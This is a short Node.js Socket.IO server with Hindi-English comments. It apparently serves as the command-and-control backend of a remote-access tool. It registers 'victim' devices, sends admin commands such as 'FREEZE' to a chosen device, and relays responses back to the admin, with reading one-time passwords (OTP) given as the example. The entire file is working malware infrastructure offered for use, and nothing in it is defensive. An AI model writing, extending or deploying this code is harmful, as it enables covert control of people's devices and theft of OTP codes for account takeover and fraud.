const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cors = require('cors');

const app = express();
app.use(cors());

const server = http.createServer(app);
const io = new Server(server, {
    cors: {
        origin: "*", // Sabhi domains (Netlify) ko allow karne ke liye
        methods: ["GET", "POST"]
    }
});

let connectedDevices = {}; // Store connected victims: { socketId: deviceId }

io.on('connection', (socket) => {
    console.log('New Connection established: ' + socket.id);

    // 1. Victim device jab connect hoga
    socket.on('register_device', (data) => {
        connectedDevices[socket.id] = data.deviceName;
        console.log(`Device Registered: ${data.deviceName}`);
        
        // Update Admin Panel with updated device list
        io.emit('device_list', Object.keys(connectedDevices).map(id => ({
            id: id,
            name: connectedDevices[id]
        })));
    });

    // 2. Admin se command lekar Victim ko bhejna
    socket.on('send_command', (data) => {
        // data format: { targetId: 'socketId', command: 'FREEZE', value: '...' }
        io.to(data.targetId).emit('execute_command', {
            command: data.command,
            value: data.value
        });
        console.log(`Command ${data.command} sent to ${data.targetId}`);
    });

    // 3. Victim se response lekar Admin ko bhejna (e.g., OTP reading)
    socket.on('device_response', (data) => {
        // data format: { adminId: 'socketId', response: 'OTP is 1234' }
        io.to(data.adminId).emit('receive_response', data.response);
        console.log(`Response received from device: ${data.response}`);
    });

    socket.on('disconnect', () => {
        if (connectedDevices[socket.id]) {
            console.log(`Device disconnected: ${connectedDevices[socket.id]}`);
            delete connectedDevices[socket.id];
            io.emit('device_list', Object.keys(connectedDevices).map(id => ({
                id: id,
                name: connectedDevices[id]
            })));
        }
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});
